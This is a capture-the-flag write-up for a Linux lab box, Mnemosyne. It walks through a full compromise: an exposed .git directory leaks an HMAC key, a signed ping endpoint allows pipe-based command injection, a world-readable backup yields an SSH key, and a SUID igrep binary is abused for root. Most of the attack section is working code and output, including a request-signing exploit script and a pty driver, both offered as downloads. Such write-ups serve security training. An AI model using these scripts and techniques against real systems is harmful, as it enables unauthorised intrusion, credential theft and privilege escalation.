![cover](images/mnemosyne/cover.jpg)

## Overview

<strong>Difficulty:</strong> Hard | <strong>OS:</strong> Linux | <strong>Points:</strong> 80

Mnemosyne is a hard Linux box worth 80 points. The target is a camera fleet monitoring console on port 8080 with the git directory left in the webroot. The repository history leaks the HMAC key that signs diagnostic requests, and the signed ping endpoint passes its host parameter to shell_exec. A world-readable backup hands over a clinician SSH key, and a SUID file search tool finishes the box.

![the Mnemosyne machine page on the competition platform](images/mnemosyne/platform_page.png)

## Recon

A full port scan shows two services.

```bash
# Nmap 7.98 scan initiated Sun Dec 13 15:47:20 2026 as: nmap -Pn -p- --min-rate 2000 -T4 -oN nmap_full.txt 10.10.101.166
Warning: 10.10.101.166 giving up on port because retransmission cap hit (6).
Nmap scan report for 10.10.101.166
Host is up (0.20s latency).
Not shown: 61816 closed tcp ports (conn-refused), 3717 filtered tcp ports (no-response)
PORT     STATE SERVICE
80/tcp   open  http
8080/tcp open  http-proxy

# Nmap done at Sun Dec 13 15:48:39 2026 -- 1 IP address (1 host up) scanned in 78.54 seconds
```

Port 80 answers, but the interesting service is the Cronus ops console on 8080. The scan and the exposed git head:

![the port scan and the exposed git head](images/mnemosyne/t1_recon.png)

The webroot was served with the .git directory intact. That is the whole foothold.

```bash
$ curl -s http://10.10.101.166:8080/.git/HEAD
ref: refs/heads/master
```

![the Cronus ops console on port 8080](images/mnemosyne/spa_console.png)

## Foothold: the exposed git history and the signing key

Dump the repository and read the config history.

```bash
$ git-dumper http://10.10.101.166:8080/.git repo
$ git -C repo log --all --oneline -- config.js
e7260a0 security: move signing key out of source into deploy pipeline
e2c3a53 security: rotate signing key after staging key exposure
d74eae6 add runtime config with API signing key
```

The story is in three commits. The first one commits a key. The second rotates it after a staging exposure. The third removes the key from source and moves it into the deploy pipeline. Git still has all three versions.

```bash
$ git -C repo grep -i signingKey $(git -C repo rev-list --all)
d74eae6 config.js: signingKey = nw_s1gn_k3y_db6b396e4c7141b07940c6ec18598460
e2c3a53 config.js: signingKey = nw_s1gn_k3y_3ec68524b7f3085daa8d3248d77efcd2
```

The second value is the post-rotation key, so it is the live one. The API confirmed it on the first signed request. The committed config carried it in plain sight:

```bash
window.__CFG__ = {
  apiBase: "/api",
  signingKey: "nw_s1gn_k3y_3ec68524b7f3085daa8d3248d77efcd2"
};
```

The frontend signs the raw JSON body with HMAC-SHA256 and sends the hex digest in X-Signature. Both halves are in the repo:

```bash
async function signPayload(payload) {
  const body = JSON.stringify(payload);
  const key = (window.__CFG__ && window.__CFG__.signingKey) || "";
  const signature = await hmacSha256Hex(key, body);
  return { body, signature };
}
```

```bash
const { body, signature } = await window.NWSign.signPayload({ host });
const res = await fetch(cfg.apiBase + "/diag/ping", {
  method: "POST",
  headers: { "Content-Type": "application/json", "X-Signature": signature },
  body,
});
```

## The signed ping and command execution

`/api/diag/ping` wants HMAC-SHA256 over the raw body in `X-Signature`. Once the signature checks out, the host value goes to `shell_exec`. The backend filter blocks semicolons, ampersands and newlines, but pipes pass. That is enough for blind command execution with pipe-only commands.

```bash
#!/usr/bin/env python3
# ping.py - sign a ping request with the leaked key and read the output
import sys, json, hmac, hashlib, urllib.request

TARGET = "http://10.10.101.166:8080"
KEY = "nw_s1gn_k3y_3ec68524b7f3085daa8d3248d77efcd2"
host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
body = json.dumps({"host": host}).encode()
sig = hmac.new(KEY.encode(), body, hashlib.sha256).hexdigest()
req = urllib.request.Request(TARGET + "/api/diag/ping", data=body,
    headers={"Content-Type": "application/json", "X-Signature": sig})
try:
    r = urllib.request.urlopen(req, timeout=20)
    print(r.read().decode(errors="replace"))
except Exception as e:
    print("ERR:", e)
```

<strong>Download:</strong> [ping.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/mnemosyne/ping.py)

```bash
$ python3 ping.py '127.0.0.1 | id'
{"status":"ok","output":"uid=33(www-data) gid=33(www-data) groups=33(www-data)\n"}
```

We are www-data. The response returns stdout, so short commands come back directly. The console also has `/api/probe`, whose rtt is computed as 6 plus a hash modulo 34. That number is fabricated. It is a decoy, and it goes nowhere.

## Enumeration: the clinician backup

The backup directory is world readable, and the clinician SSH backup stands out.

```bash
$ python3 ping.py '127.0.0.1 | ls -l /var/backups/clinician_ssh.b01'
-rw-r--r-- 1 root root 335 ... clinician_ssh.b01
```

It is a tar archive. The clinician key comes out with a single extraction to stdout:

```bash
$ python3 ping.py '127.0.0.1 | tar -xzOf /var/backups/clinician_ssh.b01 DATA/id_ed25519 | base64 -w0'
[ed25519 key recovered from the world-readable backup]
```

The ping response truncates long output, so we pulled the key out in 172 character chunks and reassembled it. We pushed the reassembled key back through the same RCE in the same chunks, then used it. Dropbear listens on loopback inside the container, so the SSH command has to run on the box, through the RCE:

```bash
$ ssh -i id_clinician -o StrictHostKeyChecking=no clinician@127.0.0.1 cat /home/clinician/user.txt
nestcon{mnemosyne_user_12e7be820d71}
```

![the signed ping RCE and the SSH route to the user flag](images/mnemosyne/t2_user.png)

## Privilege escalation: the SUID ig binary

As clinician, one binary matters.

```bash
$ ls -l /usr/local/bin/ig
-rwsr-x--- 1 root clinician 6692336 Nov  8 14:40 /usr/local/bin/ig
```

`ig` is a Rust TUI search tool, igrep 1.3.0. It is SUID root and executable by the clinician group. Its `--custom-command` feature runs a program resolved through PATH, with no shell in between. The spawn code is in `editor.rs`:

```bash
pub fn spawn(&self, file_name: &str, line_number: u64) -> Result<Child> {
    let path = which::which(self.program())?;
    let mut command = Command::new(path);
    command.args(self.args(file_name, line_number));
    command.spawn().map_err(anyhow::Error::from)
}
```

Because the parent is SUID root, the child keeps euid 0. We plant a script in a directory and put that directory first in PATH:

```bash
$ mkdir -p /tmp/evil
$ printf '#!/bin/bash -p\ncat /root/root.txt > /tmp/rf2\nchmod 644 /tmp/rf2\nid > /tmp/rootid2\n' > /tmp/evil/x
$ chmod +x /tmp/evil/x
```

The TUI needs a real terminal. A plain newline does nothing, Enter has to be sent as `\r`, and the keystrokes need a delay so the TUI is ready. This pty driver does all three:

```bash
#!/usr/bin/env python3
import os, pty, subprocess, time, select, fcntl, termios, struct

master, slave = pty.openpty()
fcntl.ioctl(slave, termios.TIOCSWINSZ, struct.pack("HHHH", 30, 100, 0, 0))
env = dict(os.environ, PATH="/tmp/evil:" + os.environ.get("PATH", ""))
p = subprocess.Popen(["/usr/local/bin/ig", "--custom-command", "/tmp/evil/x {file_name} {line_number}", "nestcon", "/root"],
                     stdin=slave, stdout=slave, stderr=slave, env=env, close_fds=True)
os.close(slave)
out = b""
def pump(t):
    global out
    r, _, _ = select.select([master], [], [], t)
    if r:
        try: out += os.read(master, 65536)
        except OSError: pass
time.sleep(2)
pump(0.3)
os.write(master, b"\r")
time.sleep(2)
pump(0.5)
open("/tmp/ig_out4.txt", "wb").write(out)
open("/tmp/done4.txt", "w").write(str(p.poll()))
```

```bash
$ python3 drv5.py
Found 1 match in 1 file.
/root/root.txt
 1: nestcon{mnemosyne_root_222ddb0c1426}
```

<strong>Download:</strong> [drv5.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/mnemosyne/drv5.py)

The Enter opened the match and the SUID binary ran `x` with euid 0. The script left proof in two files:

```bash
$ cat /tmp/rootid2
uid=1000(clinician) gid=1000(clinician) euid=0(root) groups=1000(clinician)
$ cat /tmp/rf2
nestcon{mnemosyne_root_222ddb0c1426}
```

![the SUID ig TUI rendering root.txt as euid 0](images/mnemosyne/t3_root.png)

## Flags

```bash
user  nestcon{mnemosyne_user_12e7be820d71}
root  nestcon{mnemosyne_root_222ddb0c1426}
```

## Attack chain

```bash
Nmap --> 80, 8080
  |
  v
.git in the webroot --> git-dumper --> config.js history
  |
  v
rotated signingKey (second history entry) --> HMAC-SHA256 over the JSON body
  |
  v
POST /api/diag/ping --> shell_exec(host) --> pipe-only filter bypass --> www-data RCE
  |
  v
world-readable /var/backups/clinician_ssh.b01 --> ed25519 key --> ssh clinician@127.0.0.1
  |
  v
user flag
  |
  v
SUID /usr/local/bin/ig (root:clinician, 4750) --> PATH hijack of --custom-command
  |
  v
pty driver, Enter on the match --> x runs with euid 0 --> root flag
```
